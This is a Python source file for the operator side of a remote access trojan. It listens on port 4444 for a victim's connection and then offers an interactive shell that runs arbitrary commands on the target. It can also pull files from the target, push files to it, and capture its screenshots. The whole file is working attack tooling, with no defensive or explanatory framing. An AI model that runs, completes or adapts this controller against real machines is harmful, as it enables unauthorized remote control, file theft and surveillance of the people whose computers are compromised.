import socket
from termcolor import colored
import json
import base64

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
count=1
print(colored("listening connections", "blue"))

def reliable_send(data):
    json_data = json.dumps(data)
    target.sendall(json_data.encode('utf-8'))

def reliable_recv():
    data = ''
    while True:
        try:
            data += target.recv(1024).decode('utf-8')  # ← decode bytes → str
            return json.loads(data)
        except json.JSONDecodeError:
            continue


def server():
    global s, ip, target
    try:
        s.bind(("192.168.1.8", 4444))
        s.listen(5) # can listen 5 connections

        target, ip = s.accept()
        print(colored(f"connection established from: {str(ip)}", "green"))

    except Exception as e:
        print(colored(f"error, connection not established: {e}", "red"))

def shell():
    global count
    while True:
        command = input(f"shell#~%s{str(ip)}: ")
        reliable_send(command)
        if command == 'q':
            break
        elif command[:2] == 'cd' and len(command)>1:
            continue

        # download files
        elif command[:3] == 'dcp':
            with open(command[4:], 'wb') as f:
                file = reliable_recv()
                f.write(base64.b64decode(file))

        # uploading files
        elif command[:3] == 'ucp':
            try:
                with open(command[4:], 'rb') as f:
                    reliable_send(base64.b64encode(f.read()).decode('ascii'))
            except:
                failed = 'Failed to upload'
                reliable_send(base64.b64encode(failed.encode()).decode('ascii'))

        # screenshot painel
        elif command[:7] == 'scrshot':
            with open('monitor-%d.png'% count,'wb') as f:
                img = reliable_recv()
                img_decoded = base64.b64decode(img)

                if img_decoded.startswith(b"[!!]"):
                    print(img_decoded.decode())
                else:
                    f.write(img_decoded)
                    count += 1

        else:
            res = reliable_recv()
            print(res)

server()
shell()
s.close()
